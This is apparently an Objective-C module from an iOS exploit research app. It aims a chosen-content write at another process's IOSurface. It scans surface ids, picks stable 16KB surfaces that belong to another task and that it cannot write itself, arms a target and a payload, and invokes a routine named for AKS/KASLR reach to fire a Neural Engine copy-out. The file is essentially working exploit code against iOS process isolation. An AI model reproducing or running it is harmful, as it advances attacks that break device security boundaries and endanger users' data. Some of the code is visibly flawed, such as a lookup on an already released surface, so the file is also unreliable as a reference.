//
//  P186AutoAimFire.m — the AUTO-AIM composite: census -> target file ->
//  the P044 fire, all in ONE tap.
//
//  WHY (the 2026-11-27 17 fire receipt): the sid drifts within minutes
//    (the 19:41 census's sid 8 was dead by fire time; the framebuffer
//    class had moved to 253/254/255), and the file round-trip is the
//    window. P186 closes it: the census and the fire happen in the same
//    tap, seconds apart.
//
//  THE TARGET LAW (settled by this fire + the v52 receipt):
//    - the SIZE GATE: the consumer validates size-vs-expected -- ONLY
//      16,384-byte surfaces pass (the v52 receipt: the 383 foreign hits
//      passed BECAUSE they are exactly the model's output size). The
//      framebuffer class (0xbd0000/0xf04000) is NOT aimable.
//    - the OWN-STAGING law: our prior taps' lingering surfaces pollute
//      the band -- P186 stages its census surfaces with a UNIQUE MARKER
//      and excludes any hit carrying it; P044's own v57 re-validation
//      remains the final judge.
//    - the STILLNESS law: the target must be stable across a 1.2s
//      re-diff (the v56 movers law).
//
//  THE FLOW (one tap):
//    P1  stage 16 marker-filled census surfaces (the own-staging immunity)
//    P2  the 16KB-only census: IOSurfaceLookup 1..4096; hits must be
//        16384B, marker-free, and stable across the re-diff
//    P3  AUTO-ARM: write the FOUR recipe files (p044_target.txt = the
//        fresh sid; p044_model.txt = XVRC27_127in_copyout;
//        p044_req_in.txt = 127; p044_fill.txt = the zebra list)
//    P4  invoke the P044 tap -- the full fire (its own v57/v64 gates
//        re-validate the aim honestly; its log file lands as usual)
//    P5  the composite verdict rows
//
//  NEVER sets hasKread. The write receipt class = note 164 (the
//  chosen-content foreign write). Log p186_auto_aim_log.txt.
//

#import "P186AutoAimFire.h"
#import "P044AksKaslrReach.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <string.h>
#import <unistd.h>

#define P186_BUILD @"p186-auto-aim-fire-v3-classify"
#define P186_SWEEP_MAX 4096

typedef void *(*p186_create_t)(CFDictionaryRef);
typedef uint32_t (*p186_getid_t)(IOSurfaceRef);
typedef size_t (*p186_allocsz_t)(IOSurfaceRef);
typedef IOSurfaceRef (*p186_lookup_t)(uint32_t);
typedef int (*p186_lock_t)(IOSurfaceRef, int, void *);
typedef void *(*p186_base_t)(IOSurfaceRef);
typedef BOOL (*p186_isglobal_t)(IOSurfaceRef);

/* v3 OWNERSHIP CLASSIFIER: for every resolvable candidate answer three things
   in-app, no kernel offsets needed --
     ours   = a surface THIS tap created (tracked by id)
     global = IOSurfaceIsGlobal(): the kIOSurfaceIsGlobal registry class, the
              only surfaces iOS shares across tasks by design
     rwlock = whether OUR task may take a READ-WRITE lock. Denied means the
              surface is mapped read-only for us (another task owns it), so a
              write that lands there crossed a boundary our own stores cannot.
   A candidate that is not ours, not global, and rw-denied is the one that
   makes the ANE write a cross-process result; one we can lock read-write
   proves nothing, because we could write it with memcpy. */

@implementation P186AutoAimFire

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    int fd = open([[docs stringByAppendingPathComponent:
                    @"p186_auto_aim_log.txt"] UTF8String],
                  O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        NSString *out = [s hasSuffix:@"\n"] ? s : [s stringByAppendingString:@"\n"];
        [log appendString:out];
        if (fd >= 0) { const char *p = out.UTF8String; if (p) write(fd, p, strlen(p)); }
    };

    L([NSString stringWithFormat:@"=== p186 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P186_BUILD]);
    L(@"THE AUTO-AIM COMPOSITE: census -> target file -> the P044 fire,");
    L(@"one tap, no drift window. The SIZE GATE law: only 16,384-byte");
    L(@"surfaces are aimable (the framebuffer class is NOT). The marker");
    L(@"law excludes our own staging. P044's v57/v64 gates re-validate.");
    L(@"NEVER sets hasKread.");
    L([LabDeviceProfile identBlock] ?: @"ident=?");

    void *isf = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    p186_create_t sfCreate = (p186_create_t)dlsym(isf, "IOSurfaceCreate");
    p186_getid_t  sfGetID  = (p186_getid_t)dlsym(isf, "IOSurfaceGetID");
    p186_allocsz_t sfAlloc = (p186_allocsz_t)dlsym(isf, "IOSurfaceGetAllocSize");
    p186_lookup_t sfLookup = (p186_lookup_t)dlsym(isf, "IOSurfaceLookup");
    p186_lock_t   sfLock   = (p186_lock_t)dlsym(isf, "IOSurfaceLock");
    p186_base_t   sfBase   = (p186_base_t)dlsym(isf, "IOSurfaceGetBaseAddress");
    p186_isglobal_t sfIsGlobal = (p186_isglobal_t)dlsym(isf, "IOSurfaceIsGlobal");
    if (!sfCreate || !sfGetID || !sfLookup || !sfAlloc || !sfBase) {
        L(@"[-] IOSurface symbols unresolved -- tap void");
        if (fd >= 0) { fcntl(fd, F_FULLFSYNC); close(fd); }
        return log;
    }

    /* ── P1: the marker-staged census surfaces (16KB class, marker-filled) ── */
    L(@"");
    L(@"=== P1: the marker staging (own-staging immunity) ===");
    const uint64_t mark = 0x503138364D414B31ULL;   /* "P186MAK1" */
    IOSurfaceRef ours[16];
    int nOurs = 0;
    NSDictionary *props = @{
        @"IOSurfaceWidth": @64, @"IOSurfaceHeight": @64,
        @"IOSurfaceBytesPerElement": @4,
        @"IOSurfacePixelFormat": @0x42475241,
    };
    for (int i = 0; i < 16; i++) {
        IOSurfaceRef s = sfCreate((__bridge CFDictionaryRef)props);
        if (!s) continue;
        if (sfLock && sfBase && sfLock(s, 1, NULL) == 0) {
            uint64_t *b = (uint64_t *)sfBase(s);
            for (int q = 0; q < 512; q++) b[q] = mark ^ (uint64_t)q;
            sfLock(s, 0, NULL);
        }
        ours[nOurs++] = s;
    }
    L([NSString stringWithFormat:@"[P1] %d marker surfaces staged (mark 0x%016llx)",
       nOurs, (unsigned long long)mark]);

    /* ── P2: the 16KB-only census + the stillness re-diff ── */
    L(@"");
    L(@"=== P2: the 16KB census (size gate + marker exclusion + stillness) ===");
    struct cand { uint32_t sid; uint8_t snap[64]; int stable; int ours; int global; int rwok; };
    int nClassOwn = 0, nClassForeignRW = 0, nClassForeignRO = 0;
    struct cand cands[16];
    int nCands = 0;
    for (uint32_t sid = 1; sid < P186_SWEEP_MAX && nCands < 16; sid++) {
        IOSurfaceRef f = sfLookup(sid);
        if (!f) continue;
        int mine = 0;
        for (int k = 0; k < nOurs; k++) {
            if (ours[k] && sfGetID(ours[k]) == sid) { mine = 1; break; }
        }
        if (mine) { CFRelease(f); continue; }
        size_t sz = sfAlloc(f);
        if (sz != 16384) { CFRelease(f); continue; }      /* THE SIZE GATE */
        /* the marker exclusion */
        int marked = 0;
        uint8_t snap[64];
        memset(snap, 0, sizeof snap);
        if (sfLock && sfBase && sfLock(f, 1, NULL) == 0) {
            uint8_t *b = (uint8_t *)sfBase(f);
            memcpy(snap, b, sizeof snap);
            uint64_t *q64 = (uint64_t *)b;
            for (int q = 0; q + 1 < 512; q++) {
                if ((q64[q] ^ q) == mark) { marked = 1; break; }
            }
            sfLock(f, 0, NULL);
        }
        /* the read-write lock test, while f is still alive (nothing is
           written; the lock is released at once) */
        int rwok = 0;
        if (sfLock && sfLock(f, 2 /* kIOSurfaceLockReadWrite */, NULL) == 0) {
            rwok = 1;
            sfLock(f, 2, NULL);
        }
        CFRelease(f);
        if (marked) continue;
        cands[nCands].sid = sid;
        memcpy(cands[nCands].snap, snap, sizeof snap);
        cands[nCands].stable = 0;
        cands[nCands].ours = 0;
        cands[nCands].global = sfIsGlobal ? (int)sfIsGlobal(f) : -1;
        cands[nCands].rwok = rwok;
        if (cands[nCands].ours) nClassOwn++;
        else if (cands[nCands].rwok) nClassForeignRW++;
        else nClassForeignRO++;
        L([NSString stringWithFormat:
            @"[P2] candidate sid=%u (16KB, marker-free) ours=%d global=%d rwlock=%@",
            sid, cands[nCands].ours, cands[nCands].global,
            cands[nCands].rwok ? @"OK (we could write it ourselves)" : @"DENIED (read-only for us)"]);
        nCands++;
    }
    /* the stillness re-diff: 1.2s apart (the v56 movers law) */
    usleep(1200000);
    for (int c = 0; c < nCands; c++) {
        IOSurfaceRef f = sfLookup(cands[c].sid);
        if (!f) continue;
        uint8_t snap2[64];
        memset(snap2, 0, sizeof snap2);
        if (sfLock && sfBase && sfLock(f, 1, NULL) == 0) {
            memcpy(snap2, sfBase(f), sizeof snap2);
            sfLock(f, 0, NULL);
        }
        CFRelease(f);
        if (memcmp(snap2, cands[c].snap, sizeof snap2) == 0)
            cands[c].stable = 1;
    }
    int stableN = 0;
    for (int c = 0; c < nCands; c++) {
        L([NSString stringWithFormat:@"[P2] sid=%u stable=%d",
           cands[c].sid, cands[c].stable]);
        if (cands[c].stable) stableN++;
    }
    L([NSString stringWithFormat:
       @"[P2] census done: %d candidates, %d stable", nCands, stableN]);

    for (int k = 0; k < nOurs; k++) if (ours[k]) CFRelease(ours[k]);

    /* ── P3: AUTO-ARM -- the four recipe files ── */
    L(@"");
    L(@"=== P3: AUTO-ARM ===");
    uint32_t target = 0;
    int targetRW = -1, targetGlobal = -1;
    uint16_t tile[4] = {0, 0, 0, 0};   /* this tap's run-unique fill (P3 fills) */
    L([NSString stringWithFormat:
        @"[P2] class census: not-ours+rw-denied=%d  not-ours+rw-ok=%d  ours=%d",
        nClassForeignRO, nClassForeignRW, nClassOwn]);
    /* v3 TARGET LAW: prefer a stable candidate that is NOT ours and that our
       task cannot lock read-write. Only a write there is a boundary crossing. */
    for (int pass = 0; pass < 2 && !target; pass++) {
        for (int c = 0; c < nCands; c++) {
            if (!cands[c].stable || cands[c].ours) continue;
            if (pass == 0 && cands[c].rwok) continue;       /* first: rw-denied */
            target = cands[c].sid;
            targetRW = cands[c].rwok; targetGlobal = cands[c].global;
            break;
        }
    }
    if (!target) {
        L(@"[P3] NO stable 16KB marker-free target this tap -- the lane");
        L(@"    HOLDS honestly (the aimable class is transient ANE staging;");
        L(@"    re-tap when other ANE activity is live on the device).");
        L(@"[=] NO FIRE THIS TAP. NEVER hasKread.");
        if (fd >= 0) { fcntl(fd, F_FULLFSYNC); close(fd); }
        return log;
    }
    {
        NSString *t = [docs stringByAppendingPathComponent:@"p044_target.txt"];
        NSString *m = [docs stringByAppendingPathComponent:@"p044_model.txt"];
        NSString *r = [docs stringByAppendingPathComponent:@"p044_req_in.txt"];
        NSString *f = [docs stringByAppendingPathComponent:@"p044_fill.txt"];
        [[NSString stringWithFormat:@"%u", target]
            writeToFile:t atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        [@"XVRC27_127in_copyout"
            writeToFile:m atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        [@"127"
            writeToFile:r atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        /* v2 RUN-UNIQUE FILL: four distinct FINITE fp16 tiles, new every tap
           (exponent 15 => 1.0..2.0, never NaN/Inf/zero -- the p187 fp16 law:
           finite values round-trip byte-exact through the ANE). A target that
           changes must now carry THIS tap's tiles to count as our write. */
        int nTile = 0;
        while (nTile < 4) {
            uint16_t v = (uint16_t)(0x3C00u | (arc4random() & 0x03FFu));
            int dup = 0;
            for (int k = 0; k < nTile; k++) if (tile[k] == v) dup = 1;
            if (!dup) tile[nTile++] = v;
        }
        NSMutableString *zebra = [NSMutableString string];
        for (int i = 0; i < 127; i++)
            [zebra appendFormat:@"%@%04x", (i ? @"," : @""), tile[i & 3]];
        [zebra writeToFile:f atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        L([NSString stringWithFormat:
            @"[P3] TARGET ARMED: p044_target.txt=%u (stable, 16KB, marker-free) "
            @"global=%d rwlock=%@", target, targetGlobal,
            targetRW ? @"OK -- NOT a boundary test" : @"DENIED -- a boundary test"]);
        L([NSString stringWithFormat:
            @"[P3] model=XVRC27_127in_copyout req_in=127 fill=RUN-UNIQUE %04x,%04x,%04x,%04x",
            tile[0], tile[1], tile[2], tile[3]]);
        L(@"[P3] invoking the P044 fire NOW (its v57/v64 gates re-validate)...");
    }

    /* ── P4: the fire (the full P044 tap) ── */
    NSString *p044log = [P044AksKaslrReach tap];
    L(@"");
    L(@"=== P4: the P044 fire log (verbatim) ===");
    L(p044log ?: @"(p044 tap returned nil)");

    /* ── P5: the composite verdict ── */
    L(@"");
    L(@"=== P5: COMPOSITE VERDICT ===");
    L([NSString stringWithFormat:
        @"[p186] target=%u stable=%d -- the structure match below decides. "
        @"NEVER hasKread.",
        target, 1]);

    /* v2 STRUCTURE MATCH (the note-164 proof, computed in-app): the copyout
       model writes out[i] = input_(i %% 127)'s tile, i.e. expected fp16
       element i = tile[(i %% 127) %% 4], LE, 256 elements = 512 bytes. A
       target that merely CHANGED is not a receipt; only this tap's tiles in
       this order are. */
    {
        IOSurfaceRef f = sfLookup(target);
        if (!f) {
            L([NSString stringWithFormat:
                @"[P5] sid=%u no longer resolves after the fire -- no match check",
                target]);
        } else {
            uint16_t got[256];
            int locked = 0, matched = 0;
            memset(got, 0, sizeof got);
            if (sfLock && sfBase) {
                if (sfLock(f, 1, NULL) == 0) {
                    memcpy(got, sfBase(f), sizeof got);
                    sfLock(f, 0, NULL);
                    locked = 1;
                }
            }
            CFRelease(f);
            if (!locked) {
                L(@"[P5] target lock failed -- no match check");
            } else {
                for (int i = 0; i < 256; i++)
                    if (got[i] == tile[i % 127 % 4]) matched++;
                NSMutableString *w = [NSMutableString string];
                for (int i = 0; i < 8; i++)
                    [w appendFormat:@"%@%04x", (i ? @" " : @""), got[i]];
                L([NSString stringWithFormat:
                    @"[P5] post-fire first 8 fp16: %@", w]);
                L([NSString stringWithFormat:
                    @"[P5] STRUCTURE MATCH: %d/256 elements carry this tap's tiles "
                    @"in copyout order", matched]);
                if (matched == 256)
                    L(@"[P5] *** CHOSEN-CONTENT WRITE: 256/256 -- the note-164 class "
                        "receipt on this SKU ***");
                else if (matched > 0)
                    L(@"[P5] PARTIAL match -- inspect the word map before claiming");
                else
                    L(@"[P5] NO MATCH -- the target does not hold our content; any "
                        "diff reported by P044 is not our chosen write");
            }
        }
    }

    if (fd >= 0) { fcntl(fd, F_FULLFSYNC); close(fd); }
    return log;
}

@end
